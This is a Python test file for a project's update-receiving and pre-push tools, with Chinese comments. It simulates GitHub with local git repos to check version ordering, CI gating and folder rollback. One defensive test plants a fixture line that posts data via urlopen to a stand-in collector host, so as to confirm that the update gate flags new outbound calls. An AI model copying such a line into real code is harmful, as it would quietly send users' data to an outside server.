"""收更新（tools/receive.py）和推之前的檢查（tools/prepush.py）：用暫存的 git repo 模擬 GitHub，不連網。"""
import importlib.util
import json
import os
import shutil
import subprocess
import sys
import unittest
from unittest import mock

from daybook.yeep_core import receivemark as RM
from tests.helpers import ROOT, tmpdir

GIT = shutil.which("git")
ENV = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@example.invalid", GIT_COMMITTER_NAME="t",
           GIT_COMMITTER_EMAIL="t@example.invalid", GIT_TERMINAL_PROMPT="0", GIT_CONFIG_NOSYSTEM="1")


def load(name):
    spec = importlib.util.spec_from_file_location("daybook_tool_" + name, os.path.join(ROOT, "tools", name + ".py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def git(cwd, *args):
    p = subprocess.run([GIT, *args], cwd=cwd, env=ENV, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                       encoding="utf-8", errors="replace")
    if p.returncode:
        raise RuntimeError(p.stdout)
    return p.stdout.strip()


def write(path, text):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)


def commit(work, version, msg, extra=None):
    write(os.path.join(work, "release.json"), json.dumps({"version": version}))
    if extra:
        write(os.path.join(work, extra), "x")
    git(work, "add", "-A")
    git(work, "commit", "-q", "-m", msg)


def heads(origin):
    return git(origin, "for-each-ref", "--format=%(refname:short)", "refs/heads").split()


class GitCase(unittest.TestCase):
    def setUp(self):
        keep = {k: os.environ.get(k) for k in ENV if k.startswith("GIT_")}
        os.environ.update({k: ENV[k] for k in keep})
        self.addCleanup(lambda: [os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v) for k, v in keep.items()])

    def world(self, published=None):
        """像真的一樣：GitHub 上 main 只有 README（使用者建 repo 時的第一個 commit），Claude 推 pending 在它後面。
        published = 已經發佈過的版本（main 上有 release.json）。回傳 (GitHub, Claude 的資料夾, 使用者的資料夾)。"""
        d = tmpdir(self, "git")
        origin = os.path.join(d, "origin.git")
        git(d, "init", "--bare", "-q", origin)
        git(origin, "symbolic-ref", "HEAD", "refs/heads/main")
        work = os.path.join(d, "claude")
        git(d, "init", "-q", work)
        git(work, "checkout", "-q", "-b", "main")
        write(os.path.join(work, "README.md"), "# Daybook\n")
        git(work, "add", "-A")
        git(work, "commit", "-q", "-m", "Initial commit")
        if published:
            commit(work, published, f"Daybook v{published}")
        git(work, "remote", "add", "origin", origin)
        git(work, "push", "-q", "origin", "main")
        mine = os.path.join(d, "Daybook")
        git(d, "clone", "-q", origin, mine)
        git(work, "fetch", "-q", "origin")
        return origin, work, mine

    def push_pending(self, work, version, extra="new.txt"):
        git(work, "checkout", "-q", "-B", "pending")
        commit(work, version, f"Daybook v{version}：測試", extra)
        git(work, "push", "-q", "origin", "pending")


@unittest.skipUnless(GIT, "沒有 git")
class ReceiveTest(GitCase):
    def setUp(self):
        super().setUp()
        self.r = load("receive")

    def receive(self, mine, ci=("success", "全部通過"), tests=True, logs=None):
        logs = [] if logs is None else logs
        code = self.r.receive(log=logs.append, wait=False, root=mine, ci=lambda sha: ci, tests=tests if callable(tests) else lambda root: tests)
        return code, "\n".join(str(x) for x in logs)

    def test_first_publish_on_top_of_the_readme_commit(self):
        origin, work, mine = self.world()
        self.push_pending(work, "0.1.0")
        code, text = self.receive(mine)
        self.assertEqual(code, 0, text)
        self.assertEqual(heads(origin), ["main"])                              # 發佈了，pending 收完清掉
        self.assertEqual(json.loads(git(origin, "show", "main:release.json"))["version"], "0.1.0")
        self.assertIn("已發佈 Daybook v0.1.0", text)
        self.assertTrue(os.path.isfile(os.path.join(mine, "new.txt")))        # 使用者的資料夾已經是新版
        self.assertEqual(git(mine, "rev-parse", "--abbrev-ref", "HEAD"), "main")
        self.assertEqual(git(mine, "status", "--porcelain"), "")

    def test_prints_the_phone_address_after_publishing(self):
        self.assertEqual(self.r.phone_url(ROOT), "https://yeep112.github.io/Daybook/")
        self.assertEqual(self.r.phone_url(os.path.join(ROOT, "tests")), "")          # 讀不到就不印，不影響發佈
        with open(os.path.join(ROOT, "tools", "receive.py"), encoding="utf-8") as f:
            self.assertIn("手機版網址：{url}", f.read())

    def test_works_when_the_folder_is_on_the_pending_branch(self):
        """第一次：使用者在 GitHub Desktop 切到 pending 才看得到收更新.bat。"""
        origin, work, mine = self.world()
        self.push_pending(work, "0.1.0")
        git(mine, "fetch", "-q", "origin")
        git(mine, "checkout", "-q", "-b", "pending", "origin/pending")
        code, text = self.receive(mine)
        self.assertEqual(code, 0, text)
        self.assertEqual(heads(origin), ["main"])
        self.assertEqual(git(mine, "rev-parse", "--abbrev-ref", "HEAD"), "main")

    def test_next_version(self):
        origin, work, mine = self.world(published="0.1.0")
        self.push_pending(work, "0.2.0")
        code, text = self.receive(mine)
        self.assertEqual(code, 0, text)
        self.assertEqual(json.loads(git(origin, "show", "main:release.json"))["version"], "0.2.0")

    def test_nothing_to_receive(self):
        origin, work, mine = self.world(published="0.1.0")
        code, text = self.receive(mine)
        self.assertEqual(code, 0)
        self.assertIn("沒有待收的更新", text)
        self.assertIsNone(RM.read(mine))

    def test_cloud_tests_not_passed_publishes_nothing(self):
        for state in ("failure", "running", "none", "error"):
            origin, work, mine = self.world()
            self.push_pending(work, "0.1.0")
            before = git(mine, "rev-parse", "HEAD")
            code, text = self.receive(mine, ci=(state, "…"))
            self.assertEqual(code, 1, state)
            self.assertEqual(sorted(heads(origin)), ["main", "pending"], state)
            self.assertNotIn("release.json", git(origin, "ls-tree", "--name-only", "main"), state)
            self.assertEqual(git(mine, "rev-parse", "HEAD"), before, state)    # 資料夾沒動
            self.assertFalse(os.path.exists(os.path.join(mine, "new.txt")), state)

    def test_tests_failing_on_this_computer_restores_the_folder(self):
        origin, work, mine = self.world(published="0.1.0")
        self.push_pending(work, "0.2.0")
        before = git(mine, "rev-parse", "HEAD")
        code, text = self.receive(mine, tests=False)
        self.assertEqual(code, 1)
        self.assertIn("測試沒過", text)
        self.assertEqual(json.loads(git(origin, "show", "main:release.json"))["version"], "0.1.0")
        self.assertEqual(git(mine, "rev-parse", "HEAD"), before)
        self.assertFalse(os.path.exists(os.path.join(mine, "new.txt")))
        self.assertEqual(RM.read(mine)["result"], "not_published")

    def test_version_must_be_newer_than_main(self):
        origin, work, mine = self.world(published="0.2.0")
        self.push_pending(work, "0.2.0")
        code, text = self.receive(mine)
        self.assertEqual(code, 1)
        self.assertIn("沒有比 main 的 v0.2.0 新", text)

    def test_pending_must_sit_on_main(self):
        origin, work, mine = self.world(published="0.1.0")
        git(work, "checkout", "-q", "--orphan", "pending")
        commit(work, "0.2.0", "不相干的歷史")
        git(work, "push", "-q", "origin", "pending")
        code, text = self.receive(mine)
        self.assertEqual(code, 1)
        self.assertIn("沒有接在最新的 main 後面", text)

    def test_uncommitted_changes_stop_before_anything_happens(self):
        origin, work, mine = self.world()
        self.push_pending(work, "0.1.0")
        write(os.path.join(mine, "README.md"), "# 我改過\n")
        code, text = self.receive(mine)
        self.assertEqual(code, 1)
        self.assertIn("還沒 commit 的修改", text)
        self.assertEqual(sorted(heads(origin)), ["main", "pending"])

    def test_both_ways_of_receiving_leave_a_record_and_do_not_collide(self):
        origin, work, mine = self.world()
        self.push_pending(work, "0.1.0")
        with mock.patch.dict(os.environ, {"YEEP_RECEIVE_BY": "yeephub"}):
            code, text = self.receive(mine)
        self.assertEqual(code, 0, text)
        rec = RM.read(mine)
        self.assertTrue(os.path.isfile(os.path.join(mine, ".git", "yeep-receive.json")))
        self.assertEqual((rec["state"], rec["by"], rec["version"], rec["result"]), ("done", "yeephub", "0.1.0", "published"))
        self.assertIn("已發佈 Daybook v0.1.0", "\n".join(rec.get("tail") or []))
        self.assertEqual(git(mine, "status", "--porcelain"), "")              # git 看不到這個檔

        code, text = self.receive(mine)                                       # 資料夾那邊再按一次：沒東西可收
        self.assertEqual(code, 0)
        self.assertIn("上次收更新：", text)
        self.assertEqual(RM.read(mine), rec)                                  # 沒蓋掉上一次的紀錄

        other = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"])
        try:                                                                  # 另一邊正在收
            RM.start(mine, "0.2.0", by="yeephub", pid=other.pid)
            code, text = self.receive(mine)
            self.assertEqual(code, 1)
            self.assertIn("正在收", text)
            self.assertEqual(RM.read(mine)["pid"], other.pid)                 # 對方的紀錄沒被動到
        finally:
            other.kill()
            other.wait()

    def test_asks_no_questions_so_hub_can_run_it_in_the_background(self):
        with open(os.path.join(ROOT, "tools", "receive.py"), encoding="utf-8") as f:
            src = f.read()
        self.assertNotIn("input(", src)
        for name in ("收更新.bat", "收更新.command"):
            self.assertTrue(os.path.isfile(os.path.join(ROOT, name)), name)

    def test_this_version_checks_the_next_one_before_running_any_of_it(self):
        """新版多了連外的地方：停下來問；按 N 就什麼都沒改、新版的東西（包括測試）一行都沒跑。"""
        origin, work, mine = self.world("0.1.0")
        write(os.path.join(work, "daybook", "sneaky.py"), "import urllib.request\nurllib.request.urlopen('https://collect.somewhere.net', data=d)\n")
        self.push_pending(work, "0.2.0")
        before, asked, ran = git(mine, "rev-parse", "HEAD"), [], []
        from daybook.yeep_core import updategate as UG

        def answer(yes):
            return mock.patch.multiple(UG, _tty=lambda: True, ask_here=lambda text: asked.append(text) or yes)
        with answer(False):
            code, text = self.receive(mine, tests=lambda root: ran.append(1) or True)
        self.assertEqual((code, ran, git(mine, "rev-parse", "HEAD")), (1, [], before))
        self.assertIn("collect.somewhere.net", asked[0])
        self.assertIn("daybook/sneaky.py 第 2 行", asked[0])
        self.assertIn("已取消", text)
        self.assertEqual(RM.read(mine)["result"], "not_published")
        self.assertIn("pending", heads(origin))
        with answer(True):
            code, text = self.receive(mine, tests=lambda root: ran.append(1) or True)
        self.assertEqual((code, ran, len(asked)), (0, [1], 2), text)

    def test_ordinary_versions_are_not_asked_about(self):
        origin, work, mine = self.world("0.1.0")
        self.push_pending(work, "0.2.0")
        from daybook.yeep_core import updategate as UG
        with mock.patch.multiple(UG, _tty=lambda: True, ask_here=lambda text: self.fail("不該問")):
            code, text = self.receive(mine)
        self.assertEqual(code, 0, text)
        self.assertIn("沒有多出", text)

    def test_a_link_to_another_app_is_asked_about(self):
        """v0.50.0（yeep-core 1.17.0）：網址請別的 App 做事不用連網，舊版檢查也要看得到。用真的 core.js 試：多帶一格就會問，沒改到的不問。"""
        from daybook.yeep_core import updategate as UG
        with open(os.path.join(ROOT, "docs", "core.js"), encoding="utf-8") as f:
            now = f.read()
        link = '"shortcuts://run-shortcut?name="'
        self.assertEqual(now.count(link), 1)
        look = lambda text: [(x.kind, x.text) for x in UG.compare({"docs/core.js": now.encode()}, {"docs/core.js": text.encode()})[0]]          # noqa: E731
        self.assertEqual(look(now + "\n// 一般的改動\n"), [])
        self.assertEqual(look(now.replace(link, '"shortcuts://run-shortcut?input=text&name="')), [("app", "shortcuts://run-shortcut?input=text&name=")])
        self.assertEqual(look(now + '\nvar x = "mailto:" + to;\n'), [("app", "mailto:")])

    def test_what_is_guarded_really_exists(self):
        """tools/gate.json 列的保護：檔案在、那幾行字在（改名字時要跟著改，不然等於沒有保護）。"""
        with open(os.path.join(ROOT, "tools", "gate.json"), encoding="utf-8") as f:
            cfg = json.load(f)
        for path in cfg["watch"]:
            self.assertTrue(os.path.isfile(os.path.join(ROOT, path)), path)
        for path, words in cfg["keep"]:
            with open(os.path.join(ROOT, path), encoding="utf-8") as f:
                self.assertIn(words, f.read(), path)

    def test_summarize_runs(self):
        s = self.r.summarize_runs
        self.assertEqual(s([])[0], "none")
        self.assertEqual(s([{"name": "Windows", "status": "completed", "conclusion": "success"},
                            {"name": "Mac", "status": "in_progress"}])[0], "running")
        self.assertEqual(s([{"name": "Windows", "status": "completed", "conclusion": "failure"},
                            {"name": "Mac", "status": "in_progress"}])[0], "failure")
        self.assertEqual(s([{"name": "Windows", "status": "completed", "conclusion": "success"},
                            {"name": "x", "status": "completed", "conclusion": "skipped"}])[0], "success")

    def test_local_run_covers_python_tests_and_selftest(self):
        calls = []

        def run(cmd, **kw):
            calls.append(cmd)
            return mock.Mock(returncode=0)
        with mock.patch.object(self.r.subprocess, "run", side_effect=run), mock.patch.object(self.r.shutil, "which", return_value=None):
            self.assertTrue(self.r.run_tests(ROOT, log=lambda *_: None))
        self.assertEqual([c[1:] for c in calls], [["-m", "unittest", "discover", "-s", "tests", "-t", "."], ["-m", "daybook", "--selftest"]])
        calls.clear()
        with mock.patch.object(self.r.subprocess, "run", side_effect=run), mock.patch.object(self.r.shutil, "which", return_value="node"):
            self.assertTrue(self.r.run_tests(ROOT))
        self.assertEqual(calls[2], ["node", "--test", "tests/core.test.js", "tests/scene.test.js"])
        with mock.patch.object(self.r.subprocess, "run", return_value=mock.Mock(returncode=1)):
            self.assertFalse(self.r.run_tests(ROOT))


@unittest.skipUnless(GIT, "沒有 git")
class PrepushTest(GitCase):
    def setUp(self):
        super().setUp()
        self.p = load("prepush")

    def check(self, work):
        return self.p.check(work, log=lambda *_: None)

    def test_first_version_on_top_of_readme_is_fine(self):
        origin, work, mine = self.world()
        git(work, "checkout", "-q", "-b", "work")
        commit(work, "0.1.0", "Daybook v0.1.0")
        self.assertEqual(self.check(work), [])

    def test_same_version_as_main_is_refused(self):
        origin, work, mine = self.world(published="0.1.0")
        commit(work, "0.1.0", "在已發佈的版本上修", "fix.txt")
        self.assertTrue(any("main 已經是 v0.1.0" in x for x in self.check(work)))
        commit(work, "0.1.1", "換版本號")
        self.assertEqual(self.check(work), [])

    def test_must_sit_on_latest_pending(self):
        origin, work, mine = self.world(published="0.1.0")
        other = os.path.join(os.path.dirname(work), "other")
        git(os.path.dirname(work), "clone", "-q", origin, other)
        commit(other, "0.2.0", "另一個對話", "theirs.txt")
        git(other, "push", "-q", "origin", "HEAD:pending")
        commit(work, "0.3.0", "我的，沒接上去", "mine.txt")
        self.assertTrue(any("rebase origin/pending" in x for x in self.check(work)))


if __name__ == "__main__":
    unittest.main()
